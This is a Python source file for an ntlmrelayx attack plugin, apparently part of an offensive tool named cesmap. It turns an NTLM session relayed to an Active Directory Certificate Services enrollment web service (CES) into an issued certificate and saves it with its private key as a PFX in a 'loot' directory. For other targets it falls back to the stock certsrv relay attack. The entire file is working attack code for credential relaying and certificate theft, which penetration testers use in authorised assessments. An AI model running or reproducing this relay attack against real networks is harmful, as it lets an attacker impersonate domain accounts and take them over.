"""ntlmrelayx attack that turns a relayed CES session into a certificate.

Flow (from ``cesrelayclient``): the CES answered the Type 3 POST with 200 and
the RSTR body is in ``relay_client.lastresult``. This class parses it, writes
the issued chain plus the generated private key as a PFX under
``--lootdir``, and logs the disposition or the CERTSRV_E code when the CA
refused.

A CES denial is a real result, not a failure of the relay: the code says
whether the account could not enroll in the template (CERTSRV_E_*), which is
the same information ``cesmap enroll`` prints.

Targets that are not CES URLs fall back to the stock certsrv attack
(``ADCSAttack._run``) so the wrapper does not break ``--adcs`` runs against
``/certsrv/certfnsh.asp``.
"""

from __future__ import annotations

import os
import re

from impacket import LOG
from impacket.examples.ntlmrelayx.attacks import ProtocolAttack

from cesmap import wstep

PROTOCOL_ATTACK_CLASS = "CESAttack"


def _sanitize(value: str) -> str:
    cleaned = re.sub(r"[^A-Za-z0-9._-]+", "_", value or "")
    return cleaned.strip("._") or "certificate"


class CESAttack(ProtocolAttack):
    PLUGIN_NAMES = ["HTTP", "HTTPS"]

    def _is_ces(self) -> bool:
        path = (self.target.path or "") if self.target is not None else ""
        return "_CES_" in path or path.rstrip("/").upper().endswith("/CES")

    def _identity(self, pem: bytes) -> str:
        try:
            from cryptography import x509
            from cryptography.x509.oid import ExtensionOID, NameOID

            certificate = x509.load_pem_x509_certificate(pem)
            try:
                san = certificate.extensions.get_extension_for_oid(ExtensionOID.SUBJECT_ALTERNATIVE_NAME)
                names = san.value.get_values_for_type(x509.DNSName)
                if names:
                    return names[0]
            except Exception:
                pass
            attributes = certificate.subject.get_attributes_for_oid(NameOID.COMMON_NAME)
            if attributes:
                return attributes[0].value
        except Exception:
            pass
        return self.username or "certificate"

    def run(self) -> None:
        if not self._is_ces():
            try:
                from impacket.examples.ntlmrelayx.attacks.httpattacks.adcsattack import ADCSAttack

                LOG.info("CESAttack: target is not a CES endpoint, using the certsrv ADCS attack")
                ADCSAttack._run(self)
            except Exception as error:
                LOG.error("CESAttack: fallback failed: %s" % error)
            return

        relay_client = self.relay_client
        if relay_client is None:
            LOG.error("CESAttack: no relay client, cannot read the WSTEP response")
            return
        body = getattr(relay_client, "lastresult", None)
        status = getattr(relay_client, "laststatus", None)
        if body is None:
            LOG.error("CESAttack: relay client did not cache a response")
            return

        result = wstep.parse_rstr(body, status)
        LOG.info("CESAttack: WSTEP result for %s: %s" % (self.username, result.summary()))
        if result.raw:
            lootdir = getattr(self.config, "lootdir", ".") or "."
            os.makedirs(lootdir, exist_ok=True)
            raw_path = os.path.join(lootdir, "%s-ces-response.xml" % _sanitize(self.username))
            with open(raw_path, "w", encoding="utf-8") as handle:
                handle.write(result.raw)
            LOG.info("CESAttack: raw WSTEP response saved to %s" % raw_path)

        if not result.issued:
            if result.error_name:
                LOG.error("CESAttack: enrollment refused: %s" % result.summary())
            elif result.state == wstep.PENDING:
                LOG.info("CESAttack: request pending, RequestID=%s" % result.request_id)
            else:
                LOG.error("CESAttack: no certificate issued (%s)" % (result.message or "unknown"))
            return

        relay_csr = getattr(relay_client, "csr", None)
        if relay_csr is None:
            LOG.error("CESAttack: no private key in the relay client, cannot build a PFX")
            return
        lootdir = getattr(self.config, "lootdir", ".") or "."
        os.makedirs(lootdir, exist_ok=True)
        identity = self._identity(result.certificate_pems[0])
        path = os.path.join(lootdir, "%s.pfx" % _sanitize(identity))
        try:
            from cesmap.csr import write_pfx

            write_pfx(relay_csr, result.certificate_pems, path)
            LOG.info("CESAttack: certificate for %s written to %s" % (identity, path))
        except Exception as error:
            LOG.error("CESAttack: could not write PFX: %s" % error)
            pem_path = os.path.join(lootdir, "%s.pem" % _sanitize(identity))
            with open(pem_path, "wb") as handle:
                handle.write(b"".join(result.certificate_pems))
            LOG.info("CESAttack: certificate chain written to %s (no key)" % pem_path)
